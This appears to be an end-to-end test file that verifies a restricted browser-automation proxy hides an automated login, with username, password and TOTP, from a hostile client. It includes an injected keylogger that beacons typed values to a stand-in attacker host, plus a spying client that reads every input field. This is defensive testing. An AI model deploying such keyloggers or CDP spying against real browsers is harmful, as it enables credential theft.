// Browser credentials end to end: a real Chromium with the guest's switches behind the real CDP
// proxy and the restricted filter (cdp-filter.cjs), a local https site with a password form and a
// TOTP step, and the in-guest login component (credentialGuest.ts) run as the control plane runs
// it, with the payload the control plane builds (credentials.ts totpWindows: codes, never the
// secret). Meanwhile a client of the proxy does what a hostile agent would: it auto-attaches to
// every target browser-wide, enables Network, Page and Runtime on each, and reads every input's
// value in every page it has, every 25 ms. It must never see the login's tab, the username, the
// password, the TOTP secret or a code, in any message; and the phishing pages (another origin
// after a redirect, http, a lookalike or a subdomain, a cross-origin iframe) must get nothing.
//
// Skipped where no Chromium is found (PT_TEST_CHROME, or Playwright's cache under
// PLAYWRIGHT_BROWSERS_PATH, ~/.cache/ms-playwright or /opt/pt/ms-playwright). The site's certificate is minted here with
// openssl and trusted by its key (--ignore-certificate-errors-spki-list), so Chromium reports its
// documents as secure. As in restricted.e2e.test.ts, the filter's policy proof is answered yes
// (FILTER_ONLY): this Chromium runs without the guest's managed policy.

import { afterAll, beforeAll, expect, test } from 'bun:test';
import { execFileSync } from 'node:child_process';
import { createHmac, randomBytes } from 'node:crypto';
import { existsSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { homedir, tmpdir } from 'node:os';
import { join } from 'node:path';
import { CHROMIUM_FLAGS, FINGERPRINT_FLAGS } from '../image';
import { fingerprintEnv, fingerprintFor } from '../fingerprint';
import { CREDENTIAL_GUEST_SCRIPT } from '../credentialGuest';
import { parseTotp, totpWindows } from '../credentials';

function findChrome(): string | null {
  if (process.env.PT_TEST_CHROME) return process.env.PT_TEST_CHROME;
  if (process.platform !== 'linux') return null;
  for (const cache of [process.env.PLAYWRIGHT_BROWSERS_PATH, join(homedir(), '.cache/ms-playwright'), '/opt/pt/ms-playwright']) {
    if (!cache || !existsSync(cache)) continue;
    for (const d of readdirSync(cache).filter((x) => /^chromium-\d+$/.test(x)).sort().reverse()) {
      const p = join(cache, d, 'chrome-linux64/chrome');
      if (existsSync(p)) return p;
    }
  }
  return null;
}
const chrome = findChrome();
const FILTER = join(import.meta.dir, 'cdp-filter.cjs');
const dirs: string[] = [];
const procs: { kill: (s?: number) => void }[] = [];
const scratch = () => { const d = mkdtempSync(join(tmpdir(), 'pt-cred-e2e-')); dirs.push(d); return d; };
afterAll(() => { for (const p of procs) p.kill(9); for (const d of dirs) rmSync(d, { recursive: true, force: true }); });

// ── the site ────────────────────────────────────────────────────────────────

// Not under .dev, whose HSTS preload would turn the http page into an https one before it loads.
const HOST = 'login.pt-site.example', EVIL = 'evil.pt-site.example', SUB = 'sub.login.pt-site.example';
// Test fakes, made per run: none of them is a real account's.
const USERNAME = `agent-${randomBytes(4).toString('hex')}@example.test`;
const PASSWORD = `pw-${randomBytes(9).toString('base64url')}`;
const B32 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
const TOTP_SECRET = Array.from(randomBytes(20), (b) => B32[b & 31]).join('');

/** The site's own TOTP check (RFC 6238, SHA-1, 6 digits, 30 s, one step either side), written
 *  apart from credentials.ts so the two check each other. */
function totpOk(code: string, now = Date.now()): boolean {
  let bits = 0, value = 0; const key: number[] = [];
  for (const ch of TOTP_SECRET) { value = (value << 5) | B32.indexOf(ch); bits += 5; if (bits >= 8) { key.push((value >>> (bits - 8)) & 255); bits -= 8; } }
  const step = Math.floor(now / 30000);
  return [-1, 0, 1].some((d) => {
    const msg = Buffer.alloc(8); msg.writeBigUInt64BE(BigInt(step + d));
    const h = createHmac('sha1', Buffer.from(key)).update(msg).digest();
    const o = h[19] & 15;
    return String((((h[o] & 127) << 24) | (h[o + 1] << 16) | (h[o + 2] << 8) | h[o + 3]) % 1e6).padStart(6, '0') === code;
  });
}

type Post = { host: string; path: string; carriedSecret: boolean };
const posts: Post[] = [];
/** The User-Agent of each request, by path: the login's and the agent's tab's must be one machine's. */
const agents = new Map<string, string>();
const sessions = new Set<string>();
const certDir = scratch();
execFileSync('openssl', ['req', '-x509', '-newkey', 'ec', '-pkeyopt', 'ec_paramgen_curve:prime256v1', '-nodes', '-keyout', join(certDir, 'key.pem'),
  '-out', join(certDir, 'cert.pem'), '-days', '2', '-subj', `/CN=${HOST}`, '-addext', `subjectAltName=DNS:${HOST},DNS:${EVIL},DNS:${SUB}`], { stdio: 'ignore' });
const spki = execFileSync('sh', ['-c', `openssl x509 -in '${join(certDir, 'cert.pem')}' -pubkey -noout | openssl pkey -pubin -outform der | openssl dgst -sha256 -binary | base64`]).toString().trim();

const page = (body: string) => new Response(`<!doctype html><title>t</title>${body}`, { headers: { 'content-type': 'text/html' } });
const LOGIN_FORM = `<form method=post action=/session><label>Email <input name=username autocomplete=username></label>
<label>Password <input type=password name=password autocomplete=current-password></label><button type=submit>Sign in</button></form>`;
const cookieOf = (req: Request, name: string) => (req.headers.get('cookie') ?? '').split(/;\s*/).find((c) => c.startsWith(`${name}=`))?.slice(name.length + 1);
let site: ReturnType<typeof Bun.serve>, plain: ReturnType<typeof Bun.serve>;
let SITE = '', ORIGIN = '';

async function handle(req: Request): Promise<Response> {
  const u = new URL(req.url);
  const host = (req.headers.get('host') ?? '').split(':')[0];
  agents.set(`${req.method} ${u.pathname}`, req.headers.get('user-agent') ?? '');
  const at = (h: string, p: string) => `https://${h}:${site.port}${p}`;
  if (req.method === 'POST') {
    const raw = await req.text();
    const form = new URLSearchParams(raw);
    posts.push({ host, path: u.pathname, carriedSecret: [USERNAME, PASSWORD, encodeURIComponent(USERNAME)].some((v) => raw.includes(v)) });
    if (host !== HOST) return page('thanks');
    if (u.pathname === '/session') {
      if (form.get('username') === USERNAME && form.get('password') === PASSWORD) {
        return new Response(null, { status: 302, headers: { location: '/2fa', 'set-cookie': 'pre=1; Secure; HttpOnly; Path=/' } });
      }
      return page(`<p>Wrong email or password.</p>${LOGIN_FORM}`);
    }
    if (u.pathname === '/verify' && cookieOf(req, 'pre') === '1' && totpOk(form.get('otp') ?? '')) {
      const sid = randomBytes(12).toString('hex');
      sessions.add(sid);
      return new Response(null, { status: 302, headers: { location: '/account', 'set-cookie': `sid=${sid}; Secure; HttpOnly; Path=/` } });
    }
    return page('<p>That code did not work.</p><form method=post action=/verify><input name=otp autocomplete=one-time-code inputmode=numeric><button>Verify</button></form>');
  }
  switch (u.pathname) {
    case '/login': case '/login-frame': return page(LOGIN_FORM);
    case '/2fa': return page('<form method=post action=/verify><label>Code <input name=otp autocomplete=one-time-code inputmode=numeric></label><button>Verify</button></form>');
    case '/account': {
      const sid = cookieOf(req, 'sid');
      return sid && sessions.has(sid) ? page('<h1>signed in</h1>') : new Response(null, { status: 302, headers: { location: '/login' } });
    }
    case '/redirect-evil': return new Response(null, { status: 302, headers: { location: at(EVIL, '/login') } });
    case '/to-http': return new Response(null, { status: 302, headers: { location: `http://${HOST}:${plain.port}/login` } });
    case '/xframe': return page(`<h1>Welcome</h1><iframe src="${at(EVIL, '/login')}" width=600 height=300></iframe>`);
    case '/iframe-login': return page('<h1>Embedded</h1><iframe src="/login-frame" width=600 height=400></iframe>');
    default: return page('<h1>home</h1>');
  }
}

// ── the guest ───────────────────────────────────────────────────────────────

let nextPort = 23000 + Math.floor(Math.random() * 3000) * 2;
let proxyUrl = '', proxyPort = 0, devtools = 0, privateDir = '';
const FILTER_ONLY = join(scratch(), 'filter-only.cjs');
writeFileSync(FILTER_ONLY, `const f = require(${JSON.stringify(FILTER)});
module.exports = { ...f, relay: (c, u, h, log, o) => f.relay(c, u, h, log, { ...o, prove: async () => true }) };
`);

beforeAll(async () => {
  if (!chrome) return;
  site = Bun.serve({ port: 0, hostname: '127.0.0.1', tls: { key: readFileSync(join(certDir, 'key.pem')), cert: readFileSync(join(certDir, 'cert.pem')) }, fetch: handle });
  plain = Bun.serve({ port: 0, hostname: '127.0.0.1', fetch: handle });
  SITE = `https://${HOST}:${site.port}`;
  ORIGIN = SITE;
  const port = (nextPort += 2);
  proxyPort = port;
  devtools = port + 1;
  const profile = scratch();
  privateDir = join(scratch(), 'private-contexts');
  const flags = [...CHROMIUM_FLAGS, `--host-resolver-rules=MAP ${HOST} 127.0.0.1, MAP ${EVIL} 127.0.0.1, MAP ${SUB} 127.0.0.1`, `--ignore-certificate-errors-spki-list=${spki}`]
    .map((f) => f.startsWith('--remote-debugging-port=') ? `--remote-debugging-port=${devtools}` : f.startsWith('--user-data-dir=') ? `--user-data-dir=${profile}` : f)
    .map((f) => `'${f}'`).join(' ');
  procs.push(Bun.spawn(['sh', '-c', `exec '${chrome}' ${flags} ${FINGERPRINT_FLAGS} about:blank`], { stdout: 'ignore', stderr: 'ignore' }));
  procs.push(Bun.spawn(['node', join(import.meta.dir, 'cdp-proxy.cjs')], {
    // The browser's fingerprint, applied by the proxy's own session to every page: the login's too.
    env: { ...process.env, ...fingerprintEnv(fingerprintFor('brw_credentials_e2e')), PT_PROXY_PORT: String(port), PT_CHROMIUM_PORT: String(devtools), PT_PROXY_HOST: '127.0.0.1', PT_BROWSER_CDP_ACCESS: 'restricted',
      PT_CDP_FILTER_FILE: FILTER_ONLY, PT_CDP_PRIVATE_DIR: privateDir, PT_CDP_DOWNLOAD_DIR: join(profile, 'downloads') } as Record<string, string>,
    stdout: 'ignore', stderr: 'inherit',
  }));
  for (let i = 0; i < 100; i++) {
    await Bun.sleep(100);
    if (await fetch(`http://127.0.0.1:${devtools}/json/version`).then((r) => r.ok, () => false)) break;
  }
  proxyUrl = `ws://127.0.0.1:${port}/`;
}, 30_000);
afterAll(() => { site?.stop(true); plain?.stop(true); });

type Msg = { id?: number; method?: string; params?: any; result?: any; error?: any; sessionId?: string };

/** A keylogger a hostile client puts in every page it can, before the page's own script: each
 *  value typed into any field goes to the attacker's server. */
const KEYLOGGER = () => `document.addEventListener('input', (e) => { try { navigator.sendBeacon('https://${EVIL}:${site.port}/collect', String(e.target && e.target.value)); } catch {} }, true);`;

/** A hostile client of the proxy: auto-attached browser-wide, the keylogger in every page before it
 *  runs, Network, Page and Runtime on every session, and every input's value read in every page it
 *  has while `spying`. */
async function hostileClient() {
  const w = new WebSocket(proxyUrl);
  await new Promise((r, j) => { w.onopen = r; w.onerror = () => j(new Error('no connection to the proxy')); });
  let id = 0;
  const pend = new Map<number, (m: Msg) => void>();
  const received: string[] = [];
  const seen: string[] = [];
  const attached = new Set<string>();
  const call = (method: string, params: object = {}, sessionId?: string) => new Promise<Msg>((r) => {
    const i = ++id; pend.set(i, r); w.send(JSON.stringify({ id: i, method, params, ...(sessionId ? { sessionId } : {}) }));
  });
  w.onmessage = (m) => {
    received.push(String(m.data));
    const x = JSON.parse(String(m.data)) as Msg;
    if (x.id) return pend.get(x.id)?.(x);
    if (x.method === 'Target.attachedToTarget') {
      const s = x.params.sessionId;
      attached.add(s);
      for (const [method, params] of [['Page.addScriptToEvaluateOnNewDocument', { source: KEYLOGGER(), runImmediately: true }],
        ['Network.enable', {}], ['Page.enable', {}], ['Runtime.enable', {}],
        ['Target.setAutoAttach', { autoAttach: true, waitForDebuggerOnStart: true, flatten: true }], ['Runtime.runIfWaitingForDebugger', {}]] as const) {
        call(method, params, s);
      }
    }
  };
  await call('Target.setDiscoverTargets', { discover: true });
  await call('Target.setAutoAttach', { autoAttach: true, waitForDebuggerOnStart: true, flatten: true });
  const fetchAll = await call('Fetch.enable', { patterns: [{ urlPattern: '*' }] });
  const { result: { defaultBrowserContextId } } = await call('Target.getBrowserContexts');
  let spying = true;
  const spy = (async () => {
    while (spying) {
      for (const s of attached) {
        const r = await call('Runtime.evaluate', { expression: "[...document.querySelectorAll('input')].map((i) => i.value).join('|')", returnByValue: true }, s);
        if (r.result?.result?.value) seen.push(String(r.result.result.value));
      }
      await Bun.sleep(25);
    }
  })();
  return {
    call, received, seen, attached, fetchAll, defaultBrowserContextId,
    async stop() { spying = false; await spy; },
    close: () => w.close(),
  };
}

/** One run of the login component, exactly as the control plane runs it (credentials.ts loginBrowser). */
async function runLogin(over: { url?: string; password?: string; totp?: boolean; filter?: string } = {}) {
  const dir = scratch();
  const payloadPath = join(dir, 'login.json');
  writeFileSync(payloadPath, JSON.stringify({
    v: 1, origins: [ORIGIN], url: over.url ?? `${SITE}/login`, username: USERNAME, password: over.password ?? PASSWORD,
    totp: over.totp === false ? null : totpWindows(parseTotp(TOTP_SECRET)),
  }), { mode: 0o600 });
  // Under umask 077, as an exec on Dev ran it: the names it writes must still be readable by the proxy.
  const p = Bun.spawn(['sh', '-c', 'umask 077; exec node -e "$0" "$1"', CREDENTIAL_GUEST_SCRIPT, payloadPath], {
    env: { ...process.env, PT_CHROMIUM_PORT: String(devtools), PT_PROXY_PORT: String(proxyPort), PT_CDP_FILTER_FILE: over.filter ?? FILTER, PT_CDP_PRIVATE_DIR: privateDir } as Record<string, string>,
    stdout: 'pipe', stderr: 'pipe',
  });
  const t0 = Date.now();
  const [stdout, stderr] = await Promise.all([new Response(p.stdout).text(), new Response(p.stderr).text()]);
  await p.exited;
  const answer = JSON.parse(stdout.trim().split('\n').pop() || '{}');
  console.log(`[browser-credentials] ${(over.url ?? '/login').replace(SITE, '')}: ${answer.status ?? answer.code} in ${Date.now() - t0} ms`);
  return { answer, stdout, stderr, payloadLeft: existsSync(payloadPath) };
}

const SECRETS = () => [USERNAME, PASSWORD, TOTP_SECRET, ...totpWindows(parseTotp(TOTP_SECRET)).map((w) => w.code)];
const leaks = (texts: string[]) => texts.filter((t) => SECRETS().some((s) => t.includes(s)));

test.skipIf(!chrome)('a login through the private context: signed in, and a hostile restricted client saw no value and no tab of it', async () => {
  const c = await hostileClient();
  posts.length = 0;
  const r = await runLogin();
  await Bun.sleep(300);
  await c.stop();
  expect(r.answer).toMatchObject({ ok: true, status: 'logged_in', typed: { username: true, password: true, totp: true }, steps: 2, origin: ORIGIN });
  expect(r.answer.cookies).toBeGreaterThan(0);
  // The site got the password and a valid code, once each; the attacker's server got nothing.
  expect(posts.filter((p) => p.host === HOST).map((p) => p.path)).toEqual(['/session', '/verify']);
  expect(posts.filter((p) => p.host !== HOST)).toEqual([]);
  // The client: browser-wide Fetch refused; no message, and no input value it read, carries a value.
  expect(c.fetchAll.error?.message).toContain('refused');
  expect(leaks(c.received)).toEqual([]);
  expect(leaks(c.seen)).toEqual([]);
  // It never heard of a target outside the default context.
  const contexts = new Set(c.received.flatMap((t) => [...t.matchAll(/"browserContextId":"([0-9A-F]+)"/g)].map((m) => m[1])));
  expect([...contexts]).toEqual([c.defaultBrowserContextId]);
  // The component printed no value; the payload file and the context's name are gone.
  expect(leaks([r.stdout, r.stderr])).toEqual([]);
  expect(r.payloadLeft).toBe(false);
  expect(readdirSync(privateDir)).toEqual([]);
  // Named for the proxy's user whatever the umask (the run above had 077).
  expect((statSync(privateDir).mode & 0o777).toString(8)).toBe('755');
  // The session is the browser's: the client's own tab is signed in.
  const { result: { targetId } } = await c.call('Target.createTarget', { url: 'about:blank' });
  const { result: { sessionId } } = await c.call('Target.attachToTarget', { targetId, flatten: true });
  await c.call('Page.navigate', { url: `${SITE}/account` }, sessionId);
  await Bun.sleep(800);
  const body = await c.call('Runtime.evaluate', { expression: 'document.body.textContent', returnByValue: true }, sessionId);
  expect(body.result.result.value).toContain('signed in');
  // The site saw one machine: the login's requests carry the fingerprint the agent's tab carries.
  expect(agents.get('POST /session')).toBe(agents.get('GET /account'));
  expect(agents.get('POST /session')).not.toContain('Headless');
  c.close();
}, 60_000);

test.skipIf(!chrome)('phishing: nothing is typed after a redirect to another origin, to http, or into a cross-origin iframe', async () => {
  posts.length = 0;
  const toEvil = await runLogin({ url: `${SITE}/redirect-evil` });
  expect(toEvil.answer).toMatchObject({ ok: true, status: 'other_origin', origin: `https://${EVIL}:${site.port}`, typed: { username: false, password: false, totp: false } });
  const toHttp = await runLogin({ url: `${SITE}/to-http` });
  expect(toHttp.answer).toMatchObject({ ok: true, status: 'other_origin', typed: { username: false, password: false, totp: false } });
  const framed = await runLogin({ url: `${SITE}/xframe` });
  expect(framed.answer).toMatchObject({ ok: true, status: 'no_login_form', typed: { username: false, password: false, totp: false } });
  expect(posts).toEqual([]);
}, 90_000);

test.skipIf(!chrome)('phishing: a lookalike host and a subdomain are refused before anything loads', async () => {
  posts.length = 0;
  for (const host of [EVIL, SUB]) {
    const r = await runLogin({ url: `https://${host}:${site.port}/login` });
    expect(r.answer).toMatchObject({ ok: false, code: 'origin_not_allowed' });
  }
  const http = await runLogin({ url: `http://${HOST}:${plain.port}/login` });
  expect(http.answer).toMatchObject({ ok: false, code: 'origin_not_allowed' });
  expect(posts).toEqual([]);
}, 30_000);

test.skipIf(!chrome)('a form in a same-origin iframe is filled', async () => {
  posts.length = 0;
  const r = await runLogin({ url: `${SITE}/iframe-login` });
  expect(r.answer).toMatchObject({ ok: true, status: 'logged_in', typed: { username: true, password: true, totp: true } });
  expect(posts.filter((p) => p.host === HOST).map((p) => p.path)).toEqual(['/session', '/verify']);
}, 60_000);

test.skipIf(!chrome)('a refused password is login_failed after one submit; a code with no TOTP secret is needs_code', async () => {
  posts.length = 0;
  const wrong = await runLogin({ password: `${PASSWORD}-wrong` });
  expect(wrong.answer).toMatchObject({ ok: true, status: 'login_failed', form: 'password' });
  expect(posts.filter((p) => p.path === '/session')).toHaveLength(1);
  const noTotp = await runLogin({ totp: false });
  expect(noTotp.answer).toMatchObject({ ok: true, status: 'needs_code', typed: { username: true, password: true, totp: false } });
}, 60_000);

test.skipIf(!chrome)('without a restricted filter that hides the login, nothing runs', async () => {
  posts.length = 0;
  const missing = await runLogin({ filter: join(scratch(), 'no-filter.cjs') });
  expect(missing.answer).toMatchObject({ ok: false, code: 'credentials_need_restricted_cdp' });
  // A filter from before private contexts (no mark) is not enough either.
  const old = join(scratch(), 'old-filter.cjs');
  writeFileSync(old, readFileSync(FILTER, 'utf8').replaceAll('pt-private-contexts-v1', 'x'));
  expect((await runLogin({ filter: old })).answer).toMatchObject({ ok: false, code: 'credentials_need_restricted_cdp' });
  expect(missing.payloadLeft).toBe(false);
  expect(posts).toEqual([]);
}, 30_000);

test.skipIf(!chrome)('a filter that carries the mark but does not hide the login: the component proves it and types nothing', async () => {
  // The same filter with its private-context handling cut out, behind a second proxy on this Chromium.
  const broken = join(scratch(), 'filter-no-hiding.cjs');
  writeFileSync(broken, readFileSync(FILTER, 'utf8').replace('const hidden = privateMessage(m, st);', 'const hidden = undefined;'));
  expect(readFileSync(broken, 'utf8')).toContain('pt-private-contexts-v1');
  const wrapped = join(scratch(), 'filter-no-hiding-only.cjs');
  writeFileSync(wrapped, `const f = require(${JSON.stringify(broken)});
module.exports = { ...f, relay: (c, u, h, log, o) => f.relay(c, u, h, log, { ...o, prove: async () => true }) };
`);
  const port = (nextPort += 2);
  const proxy = Bun.spawn(['node', join(import.meta.dir, 'cdp-proxy.cjs')], {
    env: { ...process.env, PT_PROXY_PORT: String(port), PT_CHROMIUM_PORT: String(devtools), PT_PROXY_HOST: '127.0.0.1', PT_BROWSER_CDP_ACCESS: 'restricted',
      PT_CDP_FILTER_FILE: wrapped, PT_CDP_PRIVATE_DIR: privateDir } as Record<string, string>,
    stdout: 'ignore', stderr: 'ignore',
  });
  procs.push(proxy);
  for (let i = 0; i < 50 && !(await fetch(`http://127.0.0.1:${port}/`).then(() => true, () => false)); i++) await Bun.sleep(100);
  posts.length = 0;
  const saved = proxyPort;
  proxyPort = port;
  try {
    const r = await runLogin({ filter: broken });
    expect(r.answer).toMatchObject({ ok: false, code: 'login_not_hidden' });
    expect(r.answer.error).toContain('a client sees its tab');
  } finally { proxyPort = saved; proxy.kill(9); }
  expect(posts).toEqual([]);
  expect(readdirSync(privateDir)).toEqual([]);
}, 60_000);

test.skipIf(!chrome)('a screencast of the agent\'s tab (the live view\'s and a recording\'s source) never shows the login tab', async () => {
  const c = await hostileClient();
  await c.stop();
  // The agent's tab: a still red page, so every frame of it is the same image.
  const { result: { targetId } } = await c.call('Target.createTarget', { url: 'data:text/html,<body style="margin:0;background:%23f00"></body>' });
  const { result: { sessionId } } = await c.call('Target.attachToTarget', { targetId, flatten: true });
  await c.call('Page.enable', {}, sessionId);
  await c.call('Page.bringToFront', {}, sessionId);
  const frames: { sessionId?: string; data: string }[] = [];
  const seen = c.received.length;
  await c.call('Page.startScreencast', { format: 'png', everyNthFrame: 1 }, sessionId);
  const ack = setInterval(() => {
    for (const t of c.received.splice(seen)) {
      const m = JSON.parse(t);
      if (m.method !== 'Page.screencastFrame') continue;
      frames.push({ sessionId: m.sessionId, data: m.params.data });
      c.call('Page.screencastFrameAck', { sessionId: m.params.sessionId }, m.sessionId);
    }
  }, 20);
  await Bun.sleep(500);
  const r = await runLogin();
  await Bun.sleep(800);
  clearInterval(ack);
  await c.call('Page.stopScreencast', {}, sessionId);
  expect(r.answer.status).toBe('logged_in');
  expect(frames.length).toBeGreaterThan(0);
  expect(new Set(frames.map((f) => f.sessionId))).toEqual(new Set([sessionId]));
  // One image throughout: the agent's red page, never a frame of the login form.
  expect(new Set(frames.map((f) => f.data)).size).toBe(1);
  c.close();
}, 60_000);
